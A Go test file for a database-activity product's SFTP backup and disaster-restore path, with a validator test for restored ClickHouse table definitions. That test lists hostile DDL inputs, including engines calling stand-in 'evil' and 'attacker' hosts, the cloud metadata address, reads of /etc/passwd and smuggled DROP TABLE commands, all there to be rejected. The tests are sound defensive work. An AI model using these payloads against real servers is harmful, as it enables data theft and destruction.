// SPDX-License-Identifier: BUSL-1.1
// Copyright (c) FK Labs LLC. Licensed under the Business Source License 1.1; see LICENSE in the repository root.

package api

import (
	"bufio"
	"context"
	"database/sql"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/ClickHouse/clickhouse-go/v2"
	"github.com/google/uuid"
	"github.com/qubesight/control-plane/internal/backupdest"
	"github.com/qubesight/control-plane/internal/backupdest/sftptest"
	"github.com/qubesight/control-plane/internal/coldtier"
	"github.com/qubesight/control-plane/internal/lifecycle"
	"github.com/qubesight/control-plane/internal/recovery"
	"github.com/qubesight/control-plane/internal/restoremode"
	"github.com/qubesight/control-plane/internal/testutil"
)

// testCHHTTP connects the HTTP interface to the test's ClickHouse (when the backup location is SFTP the streams go over HTTP).
func testCHHTTP(t *testing.T) {
	t.Helper()
	addr := os.Getenv("QUBESIGHT_TEST_CLICKHOUSE_HTTP_ADDR")
	if addr == "" {
		if os.Getenv("QUBESIGHT_REQUIRE_WORM_TESTS") == "1" {
			t.Fatal("QUBESIGHT_REQUIRE_WORM_TESTS=1 but QUBESIGHT_TEST_CLICKHOUSE_HTTP_ADDR is not set: the test did NOT run")
		}
		t.Skip("QUBESIGHT_TEST_CLICKHOUSE_HTTP_ADDR yok (ClickHouse HTTP arayüzü gerekli)")
	}
	t.Setenv("CLICKHOUSE_HTTP_ADDR", addr)
	t.Setenv("CLICKHOUSE_USER", os.Getenv("QUBESIGHT_TEST_CLICKHOUSE_USER"))
	t.Setenv("CLICKHOUSE_PASSWORD", os.Getenv("QUBESIGHT_TEST_CLICKHOUSE_PASSWORD"))
	t.Setenv("CLICKHOUSE_PASSWORD_FILE", "")
}

func insertActivity(t *testing.T, ctx context.Context, gm *GuardiumManager, id string, ts time.Time) {
	t.Helper()
	if err := gm.Repo.Conn.Exec(ctx, `INSERT INTO global_db_activity_logs (log_id, received_at, log_source, sql_timestamp, client_ip, server_ip, db_user, sql_query, request_type, source, product)
		VALUES (?, ?, 'x', ?, '10.0.0.1', '10.0.0.9', 'app', 'SELECT 1', 'DB_SQL', 'syslog', 'Oracle')`, id, ts.Add(time.Second), ts); err != nil {
		t.Fatal(err)
	}
}

func chCount(t *testing.T, ctx context.Context, gm *GuardiumManager, q string) uint64 {
	t.Helper()
	var n uint64
	if err := gm.Repo.Conn.QueryRow(ctx, q).Scan(&n); err != nil {
		t.Fatal(err)
	}
	return n
}

func sftpBackupConfig(t *testing.T, b *BackupService, srv sftptest.Server) BackupConfig {
	t.Helper()
	cfg := b.Config(context.Background())
	cfg.Enabled, cfg.LocalDir, cfg.Method = true, t.TempDir(), BackupMethodSFTP
	cfg.SFTP = SFTPTarget{Host: srv.Host, Port: srv.Port, User: srv.User, Password: srv.Password, Path: filepath.Join(t.TempDir(), "qs-yedek"), HostKey: srv.Fingerprint}
	cfg.ClickHouse = CHTarget{Enabled: true, Scope: "database", Tables: []string{}}
	if err := b.SaveConfig(context.Background(), cfg); err != nil {
		t.Fatal(err)
	}
	return b.Config(context.Background())
}

// Locked store off, backup location SFTP: finalised days are copied from ClickHouse to SFTP as encrypted Parquet (today is waited for), a late-arriving
// row makes the day be rewritten (the old copy is deleted), ClickHouse's other tables enter the encrypted stream backup, the activity table does not.
// In a disaster with only SFTP and the password: the settings, the small tables and the rows of all days return; no row is there twice.
func TestSFTPBackupWithoutLockedStoreCopiesLogsAndRestores(t *testing.T) {
	testCHHTTP(t)
	ctx := context.Background()
	gm, conn := testGM(t)
	pg := testutil.Postgres(t)
	gm.SetDB(pg)
	ensureRestoreColumnsForTest(t, conn)
	a := NewAssurance(gm)
	b := a.Backup
	now := time.Now().UTC()
	b.now = func() time.Time { return now }
	d1, d2 := now.AddDate(0, 0, -5).Truncate(24*time.Hour).Add(9*time.Hour), now.AddDate(0, 0, -4).Truncate(24*time.Hour).Add(9*time.Hour)
	for i := 0; i < 3; i++ {
		insertActivity(t, ctx, gm, uuid.NewString(), d1.Add(time.Duration(i)*time.Minute))
	}
	for i := 0; i < 2; i++ {
		insertActivity(t, ctx, gm, uuid.NewString(), d2.Add(time.Duration(i)*time.Minute))
	}
	insertActivity(t, ctx, gm, uuid.NewString(), now.Add(-time.Hour)) // today: not final yet
	for _, q := range []string{"CREATE TABLE qs_bk_small (x UInt8, s String) ENGINE = MergeTree ORDER BY x", "INSERT INTO qs_bk_small VALUES (1, 'bir'), (2, 'iki')"} {
		if err := conn.Exec(ctx, q); err != nil {
			t.Fatal(err)
		}
	}
	const pass = "sftp-felaket-parolasi-2026"
	if _, err := b.SetPassphrase(ctx, pass, "", "tester"); err != nil {
		t.Fatal(err)
	}
	srv := sftptest.Start(t, "yedekci", "sftp-parolasi")
	cfg := sftpBackupConfig(t, b, srv)

	st, err := b.OffsiteLogsTick(ctx, true)
	if err != nil || st.Source != "clickhouse" || st.Days != 2 || st.Files != 2 || st.Rows != 5 || st.Error != "" {
		t.Fatalf("iki kesin gün kopyalanmalı: %+v %v", st, err)
	}
	// A late-arriving row: the day is rewritten, the old copy is deleted.
	late := uuid.NewString()
	insertActivity(t, ctx, gm, late, d1.Add(30*time.Minute))
	if st, err = b.OffsiteLogsTick(ctx, true); err != nil || st.Days != 2 || st.Files != 2 || st.Rows != 6 {
		t.Fatalf("geç satır günü yeniden yazdırmalı: %+v %v", st, err)
	}
	var superseded, deleted int
	_ = pg.QueryRow(`SELECT count(*) FILTER (WHERE superseded_at IS NOT NULL), count(*) FILTER (WHERE deleted_at IS NOT NULL) FROM backup_log_copies`).Scan(&superseded, &deleted)
	if superseded != 1 || deleted != 1 {
		t.Fatalf("eski kopya yerini yenisine bırakmalı: %d %d", superseded, deleted)
	}
	dest, err := b.backupDestination(ctx, cfg)
	if err != nil {
		t.Fatal(err)
	}
	defer dest.Close()
	objs, _ := dest.List(ctx, destLogsDir)
	if len(objs) != 2 {
		t.Fatalf("SFTP'de iki günlük dosya olmalı: %+v", objs)
	}
	for _, o := range objs {
		rc, _ := dest.Get(ctx, o.Key)
		head := make([]byte, 4)
		_, _ = io.ReadFull(rc, head)
		rc.Close()
		if string(head) != "QSB1" {
			t.Fatalf("log kopyası şifreli olmalı: %s %q", o.Key, head)
		}
	}

	chRun, err := b.RunClickHouse(ctx, "manual", "tester")
	if err != nil || chRun.Status != "success" || chRun.VerifyOK == nil || !*chRun.VerifyOK {
		t.Fatalf("ClickHouse yedeği SFTP'ye: %+v %v", chRun, err)
	}
	tables, _ := chRun.Detail["tables"].([]any)
	var hasSmall, hasActivity bool
	for _, x := range tables {
		hasSmall = hasSmall || x == "qs_bk_small"
		hasActivity = hasActivity || x == coldActivityTbl
	}
	if !hasSmall || hasActivity {
		t.Fatalf("küçük tablo yedekte, aktivite tablosu yedek dışında olmalı: %v", tables)
	}
	if _, err := b.RunPostgres(ctx, "manual", "tester"); err != nil {
		t.Fatal(err)
	}

	// Disaster: an empty PostgreSQL and ClickHouse, only SFTP and the password.
	name, err := recovery.LatestBackup(ctx, dest, "")
	if err != nil {
		t.Fatal(err)
	}
	rc, err := dest.Get(ctx, name)
	if err != nil {
		t.Fatal(err)
	}
	br := bufio.NewReaderSize(rc, 1<<16)
	keyID, err := recovery.ArchiveKeyID(br)
	if err != nil {
		t.Fatal(err)
	}
	bkey, _, err := recovery.UnlockBackup(ctx, dest, keyID, pass)
	if err != nil {
		t.Fatal(err)
	}
	newPG := testutil.Postgres(t)
	if rep, err := recovery.RestorePostgresGuarded(ctx, newPG, br, bkey, recovery.SchemaGuard{}); err != nil || len(rep.Problems) != 0 {
		t.Fatalf("ayarlar: %+v %v", rep, err)
	}
	rc.Close()
	gm2, conn2 := testGM(t)
	gm2.SetDB(newPG)
	ensureRestoreColumnsForTest(t, conn2)
	a2 := NewAssurance(gm2)
	// The source also had a locked store but it was lost in the disaster too: the store in the restored setting is unreachable, the logs come from the SFTP copies.
	gone := coldtier.Config{Mode: coldtier.ModeExternal, Endpoint: "127.0.0.1:1", Bucket: "qubesight-worm", AccessKey: "a", SecretKey: "b"}.Normalize()
	if err := a2.ColdTier.save(ctx, gone, false); err != nil {
		t.Fatal(err)
	}
	if _, err := newPG.ExecContext(ctx, `INSERT INTO system_settings (key, value, updated_at) VALUES ($1, '"202601"'::jsonb, NOW())`, settingColdFloor); err != nil {
		t.Fatal(err)
	}
	if err := BeginDisasterCHRestore(ctx, newPG, DisasterCHParams{Source: backupdest.MethodSFTP}); err != nil {
		t.Fatal(err)
	}
	oldGrace, oldWaits := disasterGrace, disasterRetryWaits
	disasterGrace, disasterRetryWaits = 0, []time.Duration{0, 0, 0, 0}
	defer func() { disasterGrace, disasterRetryWaits = oldGrace, oldWaits }()
	// First attempt: the ClickHouse stream backup is cut midway (like a dropped connection). The job must not count as finished; the next attempt must bring the tables back.
	chObjs, _ := dest.List(ctx, destCHDir)
	if len(chObjs) != 1 {
		t.Fatalf("SFTP'de bir ClickHouse akışı olmalı: %+v", chObjs)
	}
	chFile := filepath.Join(cfg.SFTP.Path, chObjs[0].Key)
	whole, err := os.ReadFile(chFile)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(chFile, whole[:len(whole)/2], 0o600); err != nil {
		t.Fatal(err)
	}
	ds, ran, err := a2.RunDisasterRestoreAttempt(ctx)
	if !ran || err == nil || ds.Status != restoremode.StatusPending || ds.CHStreamDone {
		t.Fatalf("kesik akışta iş beklemede kalmalı: %+v %v", ds, err)
	}
	if err := os.WriteFile(chFile, whole, 0o600); err != nil {
		t.Fatal(err)
	}
	// The locked store is unreachable: it is retried two more times, from the third attempt on the logs come from the SFTP copies.
	for i := 0; i < 5 && ds.Status != restoremode.StatusDone; i++ {
		ds, _, err = a2.RunDisasterRestoreAttempt(ctx)
	}
	if ds.Status != restoremode.StatusDone || !ds.CHStreamDone || ds.Attempts != disasterColdFallbackAttempt {
		t.Fatalf("SFTP'den dönüş bitmeli (akış tamam, kilitli depo %d. denemede bırakılmış): %+v %v", disasterColdFallbackAttempt, ds, err)
	}
	if ds.Logs == nil || ds.Logs.Files != 2 || ds.Logs.Rows != 6 || ds.Source != backupdest.MethodSFTP {
		t.Fatalf("log kopyaları yüklenmeli: %+v %+v", ds, ds.Logs)
	}
	if ds.ColdUnreachable == "" {
		t.Fatal("ulaşılamayan kilitli depo duruma yazılmalı")
	}
	var floor int
	_ = newPG.QueryRow(`SELECT count(*) FROM system_settings WHERE key = $1`, settingColdFloor).Scan(&floor)
	if floor != 0 {
		t.Fatal("bütün günler ClickHouse'tayken sıcak sınır kalmamalı (sorgular ulaşılamayan depoya gitmesin)")
	}
	if n := chCount(t, ctx, gm2, `SELECT count() FROM qs_bk_small`); n != 2 {
		t.Fatalf("küçük tablo dönmeli: %d", n)
	}
	if n := chCount(t, ctx, gm2, `SELECT count() FROM global_db_activity_logs`); n != 6 {
		t.Fatalf("kesin günlerin 6 satırı dönmeli: %d", n)
	}
	if n := chCount(t, ctx, gm2, `SELECT count() FROM global_db_activity_logs WHERE log_id = '`+late+`'`); n != 1 {
		t.Fatalf("geç satır bir kez dönmeli: %d", n)
	}
	// Retry (like an interrupted job): the rows are not written twice.
	if _, err := a2.Backup.restoreOffsiteLogs(ctx, dest, a2.Backup.readKeys(ctx), "", nil); err != nil {
		t.Fatal(err)
	}
	if n := chCount(t, ctx, gm2, `SELECT count() FROM global_db_activity_logs`); n != 6 {
		t.Fatalf("yeniden yükleme çift satır üretmemeli: %d", n)
	}
}

// Locked store on, backup location SFTP: the sealed daily files (the version the product recorded) are copied encrypted to SFTP; when the copies are
// opened with the password's key and loaded into an empty ClickHouse the same rows return.
func TestSFTPBackupCopiesSealedDailyFiles(t *testing.T) {
	testCHHTTP(t)
	base := time.Now().UTC().Add(-4 * 24 * time.Hour).Truncate(24 * time.Hour).Add(10 * time.Hour)
	e := newColdEnv(t, base.Add(40*time.Hour))
	for i := 0; i < 3; i++ {
		e.insert(t, uuid.NewString(), "syslog", "Oracle", "A", "SELECT 1", base.Add(time.Duration(i)*time.Minute), base.Add(time.Duration(i)*time.Minute+time.Second))
	}
	if err := e.s.tick(e.ctx, e.cfg); err != nil {
		t.Fatal(err)
	}
	if _, err := e.s.Verify(e.ctx, e.cfg, "manual", "test", time.Time{}, time.Time{}); err != nil {
		t.Fatal(err)
	}
	if err := e.s.tick(e.ctx, e.cfg); err != nil {
		t.Fatal(err)
	}
	var sealed int
	_ = e.s.db().QueryRowContext(e.ctx, `SELECT count(*) FROM cold_days WHERE retain_until IS NOT NULL`).Scan(&sealed)
	if sealed != 1 {
		t.Fatalf("mühürlü günlük dosya: %d", sealed)
	}
	b := e.a.Backup
	srv := sftptest.Start(t, "yedekci", "sftp-parolasi")
	cfg := sftpBackupConfig(t, b, srv)
	st, err := b.OffsiteLogsTick(e.ctx, true)
	if err != nil || st.Source != "cold" || st.Files != 1 || st.Rows != 3 || st.Pending != 0 {
		t.Fatalf("mühürlü gün SFTP'ye kopyalanmalı: %+v %v", st, err)
	}
	if st2, _ := b.OffsiteLogsTick(e.ctx, true); st2.Files != 1 {
		t.Fatalf("aynı gün iki kez kopyalanmamalı: %+v", st2)
	}
	var retain time.Time
	_ = e.s.db().QueryRowContext(e.ctx, `SELECT retain_until FROM backup_log_copies`).Scan(&retain)
	if want := dayDate(base.Format("20060102")).AddDate(e.cfg.ColdYears, 0, 1); !retain.Equal(want) {
		t.Fatalf("kopya cold_years kadar tutulmalı: %s (beklenen %s)", retain, want)
	}
	dest, err := b.backupDestination(e.ctx, cfg)
	if err != nil {
		t.Fatal(err)
	}
	defer dest.Close()
	// From the SFTP copy into an empty ClickHouse.
	gm2, conn2 := testGM(t)
	gm2.SetDB(e.s.db())
	ensureRestoreColumnsForTest(t, conn2)
	a2 := NewAssurance(gm2)
	rep, err := a2.Backup.restoreOffsiteLogs(e.ctx, dest, b.readKeys(e.ctx), "", nil)
	if err != nil || rep.Files != 1 || rep.Rows != 3 {
		t.Fatalf("SFTP kopyası yüklenmeli: %+v %v", rep, err)
	}
	if n := chCount(t, e.ctx, gm2, `SELECT count() FROM global_db_activity_logs`); n != 3 {
		t.Fatalf("3 satır dönmeli: %d", n)
	}
	// It cannot be opened with another password's key: the file is skipped and written to the "not loaded" list (the other days still return).
	if r, err := a2.Backup.restoreOffsiteLogs(e.ctx, dest, [][]byte{make([]byte, 32)}, "", nil); err != nil || r.Rows != 0 || len(r.Failed) != 1 || !strings.Contains(r.Failed[0], "açılamadı") {
		t.Fatalf("yanlış anahtar reddedilmeli: %+v %v", r, err)
	}
	_ = sql.ErrNoRows
}

// The table definition in the SFTP stream: only a single MergeTree table, created in this installation's database and non-replicated; other engines, table
// functions and a second command are rejected (someone who can write a stream encrypted with the default password to the backup location can change the definition).
func TestRestorableTableDDL(t *testing.T) {
	ok, err := restorableTableDDL(chStreamTable{Table: "dash_meta", DDL: "CREATE TABLE src_db.dash_meta (`k` String, `v` UInt64) ENGINE = ReplicatedReplacingMergeTree('/clickhouse/tables/{shard}/dash_meta', '{replica}', v) ORDER BY k SETTINGS index_granularity = 8192"})
	if err != nil || ok != "CREATE TABLE IF NOT EXISTS `dash_meta` (`k` String, `v` UInt64) ENGINE = ReplacingMergeTree(v) ORDER BY k SETTINGS index_granularity = 8192" {
		t.Fatalf("çoğaltmalı tablo yerel kurulmalı: %q %v", ok, err)
	}
	if got, err := restorableTableDDL(chStreamTable{Table: "x", DDL: "CREATE TABLE db.x (`a` UInt8) ENGINE = MergeTree ORDER BY a"}); err != nil || got != "CREATE TABLE IF NOT EXISTS `x` (`a` UInt8) ENGINE = MergeTree ORDER BY a" {
		t.Fatalf("yalın MergeTree: %q %v", got, err)
	}
	for _, bad := range []chStreamTable{
		{Table: "x", DDL: "CREATE TABLE db.x (`a` String) ENGINE = URL('http://evil/', CSV)"},
		{Table: "x", DDL: "CREATE TABLE db.x (`a` String) ENGINE = File(CSV)"},
		{Table: "x", DDL: "CREATE TABLE db.x (`a` String) ENGINE = MergeTree ORDER BY a AS SELECT * FROM url('http://evil/', CSV)"},
		{Table: "x", DDL: "CREATE TABLE db.x (`a` String) ENGINE = MergeTree ORDER BY a; DROP TABLE global_db_activity_logs"},
		{Table: "x", DDL: "CREATE VIEW db.x AS SELECT 1"},
		{Table: "x` ; DROP", DDL: "CREATE TABLE db.x (`a` UInt8) ENGINE = MergeTree ORDER BY a"},
		{Table: "x", DDL: "CREATE TABLE db.x (`a` String DEFAULT (SELECT * FROM s3('http://evil/x'))) ENGINE = MergeTree ORDER BY a"},
		// SEC-02 #11: definitions that get past the text-pattern check. The MergeTree text is inside a COMMENT text, the real engine is another.
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String COMMENT ') ENGINE = MergeTree ') ENGINE = Kafka SETTINGS kafka_broker_list = '10.0.0.5:9092', kafka_topic_list = 't', kafka_group_name = 'g', kafka_format = 'JSONEachRow'"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String COMMENT ') ENGINE = MergeTree ') ENGINE = `URL`('http://169.254.169.254/x', 'CSV')"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String) ENGINE = MergeTree ORDER BY c SETTINGS disk = disk(type = 's3', endpoint = 'http://attacker/b/', access_key_id = 'a', secret_access_key = 'b')"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String) ENGINE = Buffer(db, t, 1, 10, 100, 10000, 1000000, 10000000, 100000000)"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String) ENGINE = Distributed('c', 'db', 't')"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String) ENGINE = MergeTree ORDER BY c SETTINGS storage_policy = 'evil'"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String, `d` DateTime) ENGINE = MergeTree ORDER BY c TTL d + toIntervalDay(1) TO DISK 'remote'"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String, `d` DateTime) ENGINE = MergeTree ORDER BY c TTL d + toIntervalDay(1) TO VOLUME 'cold'"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String MATERIALIZED `file`('/etc/passwd')) ENGINE = MergeTree ORDER BY c"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` UInt64 MATERIALIZED dictGet('d', 'v', 1)) ENGINE = MergeTree ORDER BY c"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String SETTINGS (max_compress_block_size = 1)) ENGINE = MergeTree ORDER BY c"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String) ENGINE = MergeTree ORDER BY c -- ; DROP TABLE y"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String) ENGINE = MergeTree ORDER BY c /* x */"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String, PROJECTION p (SELECT c ORDER BY c)) ENGINE = MergeTree ORDER BY c"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String) ENGINE = MergeTree ORDER BY c ORDER BY c"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String) ENGINE = MergeTree ORDER BY (c"},
		{Table: "x", DDL: "CREATE TABLE db.x (`c` String) ENGINE = MergeTree ORDER BY c COMMENT 'a' 'b'"},
	} {
		if got, err := restorableTableDDL(bad); err == nil {
			t.Fatalf("reddedilmeli: %q → %q", bad.DDL, got)
		}
	}
	// The definitions of the product's own tables in ClickHouse form are accepted (see TestRestorableTableDDLRoundTrip): type separators,
	// codec, default expression, skip index, TTL delete, numeric setting and comment.
	for _, ok := range []string{
		"CREATE TABLE db.t (`day` Date, `obj` String CODEC(ZSTD(3)), `cnt` UInt64, `ts` DateTime64(3, 'UTC') DEFAULT now64(3), `n` Nullable(String), `m` Map(String, Array(UInt8)), INDEX i obj TYPE bloom_filter(0.01) GRANULARITY 4) ENGINE = SummingMergeTree((cnt)) PARTITION BY toYYYYMM(day) ORDER BY (day, obj) TTL toDateTime(ts) + toIntervalDay(7) SETTINGS index_granularity = 8192 COMMENT 'yorum'",
		"CREATE TABLE `db`.`t` (`a` UInt8) ENGINE = ReplacingMergeTree ORDER BY tuple() SETTINGS index_granularity = 8192, allow_nullable_key = 1",
	} {
		if _, err := restorableTableDDL(chStreamTable{Table: "t", DDL: ok}); err != nil {
			t.Fatalf("kabul edilmeli: %q: %v", ok, err)
		}
	}
}

// The real ClickHouse definitions of the product's tables (system.tables.create_table_query) pass the check and the restored table equals the original:
// disaster recovery from the SFTP stream must be able to create these tables (the SEC-02 #11 fix must not break the real stream).
func TestRestorableTableDDLRoundTrip(t *testing.T) {
	ctx := context.Background()
	_, conn := testGM(t)
	ddls := append(append(append(append([]string{}, dashDDL...), assuranceDashDDL...), healthReportDDL...), lifecycle.DDL...)
	ddls = append(ddls, dashRepairQueueDDL, liveReconcileLogDDL, liveReconcilePairsDDL, liveReconcileSendersDDL,
		"CREATE TABLE qs_bk_small (x UInt8, s String) ENGINE = MergeTree ORDER BY x")
	var initSQL []byte
	for _, p := range []string{"../../../../pipeline/clickhouse/init.sql", "../../../pipeline/clickhouse/init.sql"} {
		if b, err := os.ReadFile(p); err == nil {
			initSQL = b
			break
		}
	}
	if len(initSQL) == 0 {
		t.Fatal("pipeline/clickhouse/init.sql bulunamadı")
	}
	tiered := map[string]bool{}
	lines := strings.Split(string(initSQL), "\n")
	for i, l := range lines {
		if c := strings.Index(l, "--"); c >= 0 {
			lines[i] = l[:c]
		}
	}
	for _, stmt := range strings.Split(strings.Join(lines, "\n"), ";") {
		stmt = strings.TrimSpace(stmt)
		i := strings.Index(stmt, "CREATE TABLE IF NOT EXISTS ")
		if i < 0 {
			continue
		}
		stmt = stmt[i:]
		if strings.Contains(stmt, "storage_policy") {
			// Tables with a cold tier (activity, unparsed logs) come from init.sql in every installation; their definitions are not created from the backup.
			tiered[strings.Fields(stmt)[5]] = true
			continue
		}
		ddls = append(ddls, stmt)
	}
	if !tiered["unparsed_logs_queue"] {
		t.Fatalf("init.sql'de soğuk katmanlı tablo bekleniyordu: %v", tiered)
	}
	for _, d := range ddls {
		if err := conn.Exec(ctx, d); err != nil {
			t.Fatalf("%s: %v", d, err)
		}
	}
	type tbl struct{ name, create string }
	rows, err := conn.Query(ctx, `SELECT name, create_table_query FROM system.tables WHERE database = currentDatabase() AND engine LIKE '%MergeTree%' ORDER BY name`)
	if err != nil {
		t.Fatal(err)
	}
	var tables []tbl
	for rows.Next() {
		var x tbl
		if err := rows.Scan(&x.name, &x.create); err != nil {
			t.Fatal(err)
		}
		tables = append(tables, x)
	}
	rows.Close()
	if len(tables) < 25 {
		t.Fatalf("ürün tabloları kurulmalıydı: %d", len(tables))
	}
	_, conn2 := testGM(t)
	shape := func(c clickhouse.Conn, name string) string {
		var engine string
		if err := c.QueryRow(ctx, `SELECT engine_full FROM system.tables WHERE database = currentDatabase() AND name = ?`, name).Scan(&engine); err != nil {
			t.Fatal(err)
		}
		r, err := c.Query(ctx, `SELECT name, type, default_kind, default_expression, compression_codec FROM system.columns WHERE database = currentDatabase() AND table = ? ORDER BY position`, name)
		if err != nil {
			t.Fatal(err)
		}
		defer r.Close()
		out := engine
		for r.Next() {
			var a, b, k, e, cc string
			if err := r.Scan(&a, &b, &k, &e, &cc); err != nil {
				t.Fatal(err)
			}
			out += "|" + strings.Join([]string{a, b, k, e, cc}, " ")
		}
		return out
	}
	for _, x := range tables {
		ddl, err := restorableTableDDL(chStreamTable{Table: x.name, DDL: x.create})
		if err != nil {
			t.Errorf("%s kabul edilmeli: %v\n%s", x.name, err, x.create)
			continue
		}
		if err := conn2.Exec(ctx, ddl); err != nil {
			t.Errorf("%s kurulamadı: %v\n%s", x.name, err, ddl)
			continue
		}
		if a, b := shape(conn, x.name), shape(conn2, x.name); a != b {
			t.Errorf("%s özgününe eşit değil:\n%s\n%s", x.name, a, b)
		}
	}
}

// A truncated ClickHouse response (io.ErrUnexpectedEOF) does not count as the end of the table: a write error returns, the stream does not appear "complete".
func TestWriteChunksTreatsTruncatedBodyAsError(t *testing.T) {
	var out strings.Builder
	if err := writeChunks(&out, io.MultiReader(strings.NewReader("abc"), &errAfter{err: io.ErrUnexpectedEOF})); err != io.ErrUnexpectedEOF {
		t.Fatalf("kesilen gövde hata olmalı: %v", err)
	}
	out.Reset()
	if err := writeChunks(&out, strings.NewReader("abc")); err != nil || out.Len() != 4+3+4 {
		t.Fatalf("temiz bitiş: %v %d", err, out.Len())
	}
}

type errAfter struct{ err error }

func (e *errAfter) Read([]byte) (int, error) { return 0, e.err }
